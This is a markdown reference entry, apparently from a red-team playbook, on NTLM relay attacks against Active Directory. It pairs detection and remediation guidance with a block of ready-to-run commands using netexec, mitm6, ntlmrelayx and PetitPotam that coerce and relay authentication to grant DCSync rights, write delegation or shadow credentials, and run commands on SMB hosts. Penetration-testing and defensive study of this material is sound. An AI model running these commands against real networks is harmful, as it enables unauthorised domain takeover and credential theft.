---
id: AD-NTLM-RELAY
title: "NTLM Relay to LDAP / SMB (ntlmrelayx)"
category: active-directory
attack: ["T1557.001", "T1187"]
platforms: ["linux", "windows", "network", "ad"]
tags: ["ntlm", "relay", "ldap", "smb-signing", "mitm6"]
tools: ["impacket", "responder", "mitm6", "petitpotam", "netexec"]
risk: high
---
# NTLM Relay to LDAP / SMB (ntlmrelayx)

> **ATT&CK:** T1557.001, T1187 · **Category:** Active Directory · **Platforms:** linux, windows, network, ad · **OPSEC risk:** high

## Overview

NTLM authentication provides no binding between the client and the server it is talking to, so an attacker who captures or coerces an NTLM authentication can forward (relay) it to a third service and act as the victim there. Relaying a machine account to LDAP/LDAPS on a DC enables Resource-Based Constrained Delegation, Shadow Credentials, or ACL grants (e.g. DCSync); relaying a privileged user to SMB on hosts without signing yields code execution. It is one of the most reliable paths from an unauthenticated network foothold to domain compromise.

## Commands

```bash
# Enumerate hosts where SMB signing is NOT required to build a valid SMB relay target list.
netexec smb <TARGET_CIDR> --gen-relay-list relay_targets.txt
# Spoof DHCPv6/DNS over IPv6 so Windows clients resolve WPAD/auth to the attacker (pair with ntlmrelayx; edit Responder.conf to turn SMB/HTTP off if also using Responder).
mitm6 -d <DOMAIN> -i <IFACE>
# Relay coerced machine auth to LDAPS; adds a computer account and writes RBCD on the victim object for takeover.
ntlmrelayx.py -6 -t ldaps://<DC_FQDN> -wh <ATTACKER_WPAD> -smb2support --delegate-access
# Relay a privileged account to LDAP and grant the named user DCSync (replication) rights over the domain.
ntlmrelayx.py -t ldaps://<DC_FQDN> -smb2support --escalate-user <LOW_PRIV_USER>
# Relay to LDAPS and add a Key Credential (Shadow Credential) to the victim for later PKINIT auth.
ntlmrelayx.py -t ldaps://<DC_FQDN> -smb2support --shadow-credentials --shadow-target '<VICTIM_COMPUTER>$'
# Relay to SMB on signing-disabled hosts and execute a command as the relayed account.
ntlmrelayx.py -tf relay_targets.txt -smb2support -c '<POWERSHELL_ONELINER>'
# Coerce the DC machine account to authenticate to the relay listener so it can be forwarded to LDAP.
python3 PetitPotam.py -u <USER> -p '<PASSWORD>' -d <DOMAIN> <RELAY_LHOST> <TARGET_DC_IP>
```

## Detection & OPSEC

mitm6 emits a flood of ICMPv6 Router Advertisements / spoofed DHCPv6 and DNS answers (detectable as a rogue DHCPv6 server and sudden WPAD lookups); Responder answers LLMNR/NBT-NS/mDNS. The relayed authentication lands on the target as event 4624 logon type 3 from the attacker host for the coerced account (frequently a machine account authenticating to an unexpected host). LDAP writes made through the relay appear as 5136 (directory object modified) on msDS-AllowedToActOnBehalfOfOtherIdentity / msDS-KeyCredentialLink / nTSecurityDescriptor, 4742 (computer account changed), and 4741 (computer account created) for the RBCD machine. Relays that use --remove-mic depend on CVE-2019-1040; enforced MIC causes the relay to fail. Broad poisoning is very noisy; a single targeted coercion relayed to one DC is far quieter. Defender for Identity flags relay and RBCD/Shadow-Credential writes.

## Remediation

Require SMB signing on all hosts and enforce LDAP signing plus LDAP channel binding on DCs ('Domain controller: LDAP server signing requirements = Require signing' and the channel-binding token enforcement registry/June-2023 default). Enable Extended Protection for Authentication (EPA) on HTTP services, especially AD CS web enrollment, Exchange and LDAPS. Disable NTLM where feasible and audit it via 'Network security: Restrict NTLM'. Mitigate mitm6 by disabling IPv6 if unused or deploying RA Guard / DHCPv6 Guard, and neutralise WPAD (GPO 'Turn off Multicast Name Resolution' plus a WPAD DNS record that resolves nowhere). Keep CVE-2019-1040 (MIC) and PetitPotam patches current, and set MachineAccountQuota to 0 so attackers cannot create the computer account RBCD requires.

## References

- https://attack.mitre.org/techniques/T1557/001/
- https://www.thehacker.recipes/ad/movement/ntlm/relay
- https://en.hackndo.com/ntlm-relay/

